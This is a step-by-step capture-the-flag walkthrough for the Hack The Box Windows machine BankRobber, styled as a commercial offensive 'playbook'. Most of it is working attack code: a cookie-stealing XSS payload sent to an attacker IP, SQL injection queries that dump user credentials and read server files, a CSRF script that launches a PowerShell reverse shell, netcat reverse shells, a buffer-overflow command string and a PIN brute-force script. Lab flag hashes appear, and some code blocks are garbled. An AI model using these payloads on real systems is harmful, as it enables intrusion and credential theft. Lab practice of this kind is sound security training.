# ⚡ SecLabs Playbook: BankRobber

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Insane-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **BankRobber** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `BankRobber` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Insane |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

Enumeración

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

```jsx
fromId=3&toId=2&amount=76&comment=%3Cimg%20src%3Dx%20onerror%3D%22new%20Image%28%29.src%3D%27http%3A%2F%2F10.10.14.8%2F%3Fc%3D%27%2Bbtoa%28document.cookie%7C%7C%27EMPTY%27%29%22%3E
```

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

```jsx
1' UNION SELECT null, user(), null-- -
```

![step_08.png](./images/step_08.png)

```jsx
1' UNION SELECT null, database(), null-- -
```

![step_09.png](./images/step_09.png)

```jsx
1' UNION ALL SELECT NULL, GROUP_CONCAT(table_name), NULL
FROM information_schema.tables

> **Assessment Query / Target Milestone:** WHERE table_schema='bankrobber'-- -
```

![step_10.png](./images/step_10.png)

```jsx
1' UNION ALL SELECT NULL, GROUP_CONCAT(column_name), NULL
FROM information_schema.columns

> **Assessment Query / Target Milestone:** WHERE table_schema='bankrobber' AND table_name='users'-- -
```

![step_11.png](./images/step_11.png)

```jsx
1' UNION ALL SELECT NULL,
CONCAT_WS(0x0a, GROUP_CONCAT(CONCAT(username,0x3a,password) SEPARATOR 0x0a)),
NULL
FROM bankrobber.users-- -
```

![step_12.png](./images/step_12.png)

```jsx
1' UNION ALL SELECT NULL, LOAD_FILE('C:/xampp/apache/conf/httpd.conf'), NULL-- -
```

![step_13.png](./images/step_13.png)

```jsx
1' UNION ALL SELECT NULL, LOAD_FILE('C:/Windows/win.ini'), NULL-- -
```

![step_14.png](./images/step_14.png)

```jsx
1' UNION ALL SELECT NULL, LOAD_FILE('C:/XAMPP/htdocs/admin/backdoorchecker.php'), NULL-- -
```

![step_15.png](./images/step_15.png)

![step_16.png](./images/step_16.png)

```jsx
fromId=3&toId=4&amount=4&comment=<script+src%3dhttp%3a//10.10.14.8/script.js></script>
```

![step_17.png](./images/step_17.png)

![step_18.png](./images/step_18.png)

![step_19.png](./images/step_19.png)

![step_20.png](./images/step_20.png)

* **Observed Evidence / Output:** 4de6be1b35f65b8281ea5c7cf7075b2e

![step_21.png](./images/step_21.png)

```jsx
cat script.js
var x=new XMLHttpRequest();
x.open('POST','[http://localhost/admin/backdoorchecker.php](http://localhost/admin/backdoorchecker.php)');
x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');
x.withCredentials=true;
x.send('cmd='+encodeURIComponent(
'dir|powershell -NoP -W Hidden -c "$c=New-Object Net.Sockets.TCPClient(\'10.10.14.8\',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=[Text.Encoding]::ASCII.GetString($b,0,$i);$r=(iex $d|Out-String);$o=[Text.Encoding]::ASCII.GetBytes($r);$s.Write($o,0,$o.Length)}"'
));
```

Escalada 

netstat -ano

![step_22.png](./images/step_22.png)

```jsx
chisel server —port 1234 reverse
```

```jsx
.\chisel.exe client 10.10.14.8:1234 * **Observed Evidence / Output:** 910:127.0.0.1:910
```

![step_23.png](./images/step_23.png)

```jsx
C:\Users\Public\nc.exe 10.10.14.3 4444 -e cmd.exe
```

![step_24.png](./images/step_24.png)

```jsx
 msf-pattern_create -l 150
```

```jsx
msf-pattern_offset -q 0Ab1
```

![step_25.png](./images/step_25.png)

![step_26.png](./images/step_26.png)

![step_27.png](./images/step_27.png)

```jsx
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9AbC:\Users\Cortin\Desktop\nc64.exe -e cmd.exe 10.10.14.8 9001
```

09f3b8ad1aa0afbec27961f53f04f644

![step_28.png](./images/step_28.png)

```jsx

from pwn import *
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 910

for i in range(10000):
    code = f"{i:04d}"           # 4 dígitos con ceros a la izquierda
    try:
        r = remote(HOST, PORT, level='error')
        r.recvuntil(b"[$] ", timeout=2)     # espera al prompt
        r.sendline(code.encode())
        resp = r.recvline(timeout=2) or b""
        r.close()
    except Exception as e:
        log.warning(f"Error con {code}: {e}")
        continue

    # si NO aparece "Access denied", lo damos por válido
    if b"Access denied" not in resp:
        log.success(f"Valid code found: {code}")
        print(resp.decode(errors='ignore').strip())
        break

    if i % 100 == 0:
        log.info(f"Probados hasta {code}")

else:
    log.failure("No code válido encontrado.")
```

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
